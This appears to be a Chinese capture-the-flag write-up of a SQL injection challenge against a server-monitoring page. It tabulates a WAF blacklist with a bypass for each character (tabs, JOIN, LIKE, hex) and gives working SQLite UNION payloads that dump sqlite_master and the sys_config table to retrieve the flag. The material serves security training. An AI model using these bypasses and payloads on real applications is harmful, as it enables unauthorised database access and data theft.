# 小E的管理系统
访问：http://靶机地址/

看到服务器访问页面，输入1，提交，返回服务器1的CPU使用率和内存使用率
进入开发者工具，查看网页源码可知，刚刚的查询语句，查询过程是向http://靶机地址/query.php?id=1 传参，直接访问地址可见json格式文本
>[{"id":1,"cpu":"23%","ram":"45%","status":"Online","lastChecked":"2025-10-09 11:02:41"}]

尝试常见注入语句`1' OR '1'='1`报错`{"error":"Firewall blocked"}`；说明传入参数被防火墙(waf)拦截，直接尝试`id=%20`即id=空格，被拦截，再尝试`id=%27`即id='，被拦截。
类似语句多次尝试可获得waf的拦截名单
| 黑名单     | 绕过方式                                                           |
| ---------- | ------------------------------------------------------------------ |
| “ ”(空格)  | 可以通过 **(表达式)** 和 **空白符**（较为常见的比如制表符%09）绕过 |
| '(单引号)  | **16进制写法** 或 **SUBSTR()** 函数绕过                            |
| "(双引号)  | 无需绕过                                                           |
| ,(逗号)    | **JOIN**或**FROM**绕过                                             |
| /(斜杠)    | 无需绕过                                                           |
| ;(分号)    | 无需绕过                                                           |
| +(加号)    | 无需绕过                                                           |
| =(等于号)  | 使用**LIKE**， **>** 或 **<** 来绕过                               |
| --(注释符) | 无需绕过                                                           |

接下来开始构造查询语句：
首先尝试获取数据库版本，查询`version()`，因为原查询有5列，此处的联合查询也应当补齐5列
>1%09UNION%09SELECT%09*%09FROM(SELECT%09version())%09JOIN%09(SELECT%091)%09JOIN%09(SELECT%092)%09JOIN%09(SELECT%093)%09JOIN%09(SELECT%094)

>原为`1 UNION SELECT * FROM(SELECT VERSION()),1,2,3,4`

>{"error":"database error: Unable to prepare statement: no such function: version"}

报错,怀疑这个数据库不是**MySQL**,而是**SQLite**，那么查询`sqlite_version()`：
>1%09UNION%09SELECT%09*%09FROM(SELECT%09sqlite_version())%09JOIN%09(SELECT%091)%09JOIN%09(SELECT%092)%09JOIN%09(SELECT%093)%09JOIN%09(SELECT%094)

>原为`1 UNION SELECT * FROM(SELECT sqlite_version()),1,2,3,4`

成功，返回
>[{"id":"**3.46.1**","cpu":1,"ram":2,"status":3,"lastChecked":4}]
>(其中3.46.1为sqlite版本)

那么接下来查询表名，在SQLite的系统表sqlite_master中刚好有5列，一般由type,name,tbl_name,rootpage,sql组成，所以直接查询
>1%09UNION%09SELECT%09*%09FROM%09sqlite_master

>原为`1 UNION SELECT * FROM sqlite_master`

返回：

      {"id":"index","cpu":"sqlite_autoindex_sys_config_1","ram":"sys_config","status":4,"lastChecked":null}
      {"id":"table","cpu":"node_status","ram":"node_status","status":2,"lastChecked":"CREATE TABLE node_status (\n    node_id INTEGER PRIMARY KEY,\n    cpu_usage VARCHAR(10),\n    ram_usage VARCHAR(10),\n    status VARCHAR(15) CHECK(status IN ('Online','Offline','Maintenance')),\n    last_checked DATETIME DEFAULT CURRENT_TIMESTAMP\n)"}
      {"id":"table","cpu":"sqlite_sequence","ram":"sqlite_sequence","status":5,"lastChecked":"CREATE TABLE sqlite_sequence(name,seq)"}
      {"id":"table","cpu":"sys_config","ram":"sys_config","status":3,"lastChecked":"CREATE TABLE sys_config (\n    id INTEGER PRIMARY KEY AUTOINCREMENT,\n    config_key VARCHAR(50) UNIQUE,\n    config_value TEXT\n)"}

阅读返回内容可知：
| 类型 | 名称                          | 列名1   | 列名2      | 列名3        | 列名4  | 列名5        |
| ---- | ----------------------------- | ------- | ---------- | ------------ | ------ | ------------ |
| 索引 | sqlite_autoindex_sys_config_1 | ---     | ---        | ---          | ---    | ---          |
| 表   | node_status                   | node_id | cpu_usage  | ram_usage    | status | last_checked |
| 表   | sqlite_sequence               | ---     | ---        | ---          | ---    | ---          |
| 表   | sys_config                    | id      | config_key | config_value | ---    | ---          |

显然，flag肯定在表**node_status**或表**sys_config**中，那么接下来我们打印两个表中所有的数据：
1. 先是表node_status，查询
   >1%09UNION%09SELECT%09*%09FROM%09node_status

   >原为`1 UNION SELECT * FROM node_status`
   
   返回

         {"id":1,"cpu":"23%","ram":"45%","status":"Online","lastChecked":"2025-10-09 12:13:48"}
         {"id":2,"cpu":"67%","ram":"82%","status":"Online","lastChecked":"2025-10-09 12:13:48"}
         {"id":3,"cpu":"5%","ram":"18%","status":"Maintenance","lastChecked":"2025-10-09 12:13:48"}
         {"id":4,"cpu":"54%","ram":"38%","status":"Online","lastChecked":"2025-10-09 12:13:48"}
         {"id":5,"cpu":"99%","ram":"87%","status":"Online","lastChecked":"2025-10-09 12:13:48"}
         {"id":6,"cpu":"26%","ram":"25%","status":"Maintenance","lastChecked":"2025-10-09 12:13:48"}
         {"id":7,"cpu":"78%","ram":"76%","status":"Online","lastChecked":"2025-10-09 12:13:48"}
         {"id":8,"cpu":"-","ram":"-","status":"Offline","lastChecked":"2025-10-09 12:13:48"}
         {"id":9,"cpu":"61%","ram":"82%","status":"Maintenance","lastChecked":"2025-10-09 12:13:48"}

   没有flag
2. 然后是表sys_config，查询
   >1%09UNION%09SELECT%09*%09FROM(SELECT%09*%09FROM%09sys_config)JOIN(SELECT%091)JOIN(SELECT%092)

   >原为`1 UNION SELECT * FROM (SELECT * FROM sys_config),1,2`

   返回
   
         {"id":2,"cpu":"flag","ram":"flag{Flag值}","status":1,"lastChecked":2}

获得flag，尝试提交，成功


